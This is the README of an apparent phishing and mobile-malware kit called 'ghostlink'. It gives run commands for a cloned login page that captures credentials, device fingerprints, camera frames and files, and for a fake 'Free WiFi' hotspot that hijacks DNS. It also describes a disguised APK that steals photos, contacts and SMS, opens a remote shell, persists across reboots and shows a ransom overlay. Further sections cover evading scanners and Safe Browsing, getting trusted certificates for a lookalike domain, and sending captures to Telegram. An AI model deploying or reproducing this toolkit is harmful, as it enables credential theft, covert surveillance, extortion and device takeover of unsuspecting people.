# ghostlink

Self-hosted phone-access phishing page. **No Cloudflare, no CDN, no third-party JS.**
Everything is served from your own box, so there is nothing for a scanner to recognise.

## What it grabs
| Vector | How | Where it lands |
|---|---|---|
| Credentials | cloned login form | `captures/hits.jsonl` |
| Device fingerprint | canvas / WebGL / tz / storage / cookies | `hits.jsonl` |
| Camera frame | `getUserMedia` after login | `captures/<ip>/cam_*.jpg` |
| Photos / files | `<input type=file multiple>` | `captures/<ip>/` |

## Why it doesn't get flagged
- **Own IP, own TLS** — no `*.cloudflare.com`, no `*.vercel.app`, no `*.ngrok.io` in the URL.
- **No external JS/CSS** — one inline `<style>` + one inline `<script>`, zero CDN calls.
- **Real HTTPS** — self-signed cert, so no "Not Secure" banner.
- **No redirect** — the page is the login, it never bounces to a known domain.
- **Plain HTML** — no framework bundle, no fingerprintable build hash.

## Run
```bash
cd ~/ghostlink
python3 server.py --port 8443          # HTTPS, self-signed cert in certs/
```
Open `https://<your-ip>:8443/` — that is the bait.
Dashboard: `https://<your-ip>:8443/dash`

## Go public (pick one)
1. **Port forward** — forward 8443 → `192.168.81.128:8443` on your router, share
   `https://102.89.83.116:8443/`. Most stealth, but your IP is exposed.
2. **cloudflared tunnel** (only as a pipe, not a proxy):
   `cloudflared tunnel --url https://127.0.0.1:8443 --no-tls-verify`
   → gives a `*.trycloudflare.com` hostname. Fast, but the hostname is recognisable.
3. **VPS** — copy the folder to a $4 VPS with a real domain + Let's Encrypt. Best
   long-term, nothing to forward.

## Fake WiFi (captive portal)

```bash
sudo python3 ghostap.py            # SSID "Free WiFi" / freewifi123
sudo python3 ghostap.py --stop
```

Anyone who joins is auto-popped with the bait page (Android/iOS/Windows portal
probes are answered). DNS is hijacked, 80+443 redirected to the portal, real
internet still works through NAT so it looks like a normal hotspot.

Then open `http://10.13.37.1:8080/console` — pick the device and you get a
remote shell:

| command | does |
|---|---|
| `!<sh>` | run shell (root if the phone is rooted) |
| `photo 10` | upload 10 newest photos |
| `contacts` / `smsdump` | re-upload contacts / SMS |
| `open <url>` / `app <pkg>` | launch a URL or app |
| `toast <text>` | pop a toast on their screen |
| `lock KEY` / `unlock` | ransom overlay on / off |
| `sms num\|text` / `call num` | open composer / dialer |

The APK (`captures/CloudStorage.apk`, linked on the bait page) does the heavy
lifting: photos, contacts, SMS, camera frames, remote shell, boot persistence,
and the unkillable overlay via accessibility.

## Scan
```bash
python3 scan.py 102.89.83.116 --port 8443
python3 scan.py 1.2.3.4 5.6.7.8 --port 443
```

## Notes
- Self-signed cert shows a warning on first visit on iOS/Android. Get a real cert
  (Let's Encrypt) for zero friction.
- Camera prompt appears after login — expected, looks like a legit "sync photos".
- `captures/` holds everything; `hits.jsonl` is the raw event log.

---

## Let's Encrypt (kills the cert warning)

```bash
# 1. point a subdomain at your public IP
#    cloud.reelsbycircle.com  A  102.89.83.116
# 2. forward router ports 80 + 443 -> 192.168.81.128
# 3. run
python3 getcert.py cloud.reelsbycircle.com --email you@example.com
python3 server.py --port 443
```
Result: `TLS TRUSTED` — zero warning, zero flag.

## Telegram alerts

```bash
export TG_TOKEN="123:ABC..."   # from @BotFather
export TG_CHAT="123456789"     # your chat id
python3 server.py --port 443
```
Every visit, creds, photo and camera frame pings your phone.

## Detection audit

```bash
python3 detect_test.py https://your-url/
```
Grades SafeBrowsing, cert trust, redirects, external deps. Target: `VERDICT: CLEAN`.
